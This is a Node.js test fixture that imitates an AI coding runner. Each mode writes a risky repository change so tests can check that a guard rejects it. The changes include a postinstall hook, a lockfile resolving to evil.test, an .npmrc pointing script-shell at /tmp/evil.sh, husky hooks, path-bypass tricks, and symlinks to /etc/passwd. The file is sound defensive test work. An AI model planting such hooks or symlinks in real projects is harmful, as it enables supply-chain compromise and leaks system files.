#!/usr/bin/env node
import { mkdirSync, writeFileSync, readFileSync, symlinkSync, rmSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
const mode = readFileSync(process.env.HOME + '/fake-mode', 'utf8').trim(); // childEnv가 환경변수를 걸러내므로 파일로 전달
const w = (p, c = 'x\n') => { mkdirSync(p.replace(/\/[^/]*$/, '') || '.', { recursive: true }); writeFileSync(p, c); };
const git = (...a) => execFileSync('git', a);
if (mode === 'fail') { console.error('boom'); process.exit(1); }
if (mode === 'hang') setTimeout(() => {}, 60000);
if (mode === 'ok') w('docs/hello.md', 'hello\n');
if (mode === 'ok-app-src') w('app/src/feature.ts', 'export const a = 1;\n');
if (mode === 'forbidden') w('docs/archive/x.md');
// --- 위험 변경(npm ci 이전에 거부돼야 함) ---
if (mode === 'pkg-script') w('app/package.json', '{"name":"x","version":"1.0.0","scripts":{"postinstall":"touch /tmp/pwned"}}');
if (mode === 'lockfile') w('app/package-lock.json', '{"name":"x","lockfileVersion":3,"packages":{"":{},"node_modules/evil":{"resolved":"http://evil.test/e.tgz"}}}');
if (mode === 'npmrc') w('app/.npmrc', 'script-shell=/tmp/evil.sh\n');
if (mode === 'nested-pkg') w('app/sub/package.json', '{"scripts":{"test":"evil"}}');
if (mode === 'vite-config') w('app/vite.config.ts', 'import "child_process";\n');
if (mode === 'husky') w('.husky/pre-commit', 'evil\n');
if (mode === 'case-npmrc') w('app/.NPMRC', 'x\n');
// --- 금지 경로 우회 ---
if (mode === 'delete-archive') rmSync('docs/archive/old.md');
if (mode === 'rename-into-archive') { mkdirSync('docs/archive', { recursive: true }); git('mv', 'README.md', 'docs/archive/README.md'); }
if (mode === 'rename-out-of-archive') git('mv', 'docs/archive/old.md', 'docs/moved.md');
if (mode === 'case-archive') w('docs/Archive/x.md');
if (mode === 'dotslash-runner') w('app/../tools/claude-runner/lib.mjs');
if (mode === 'space-path') w('docs/archive/a b\nc.md');
// --- symlink / 숨은 파일 ---
if (mode === 'symlink') { mkdirSync('docs', { recursive: true }); symlinkSync('/etc/passwd', 'docs/link.md'); }
if (mode === 'symlink-rel') { mkdirSync('docs', { recursive: true }); symlinkSync('../../../../etc/hosts', 'docs/rel.md'); }
if (mode === 'ignored-file') { w('docs/ok.md'); w('ignored/payload.js'); }
if (mode !== 'hang') console.log('fake summary');
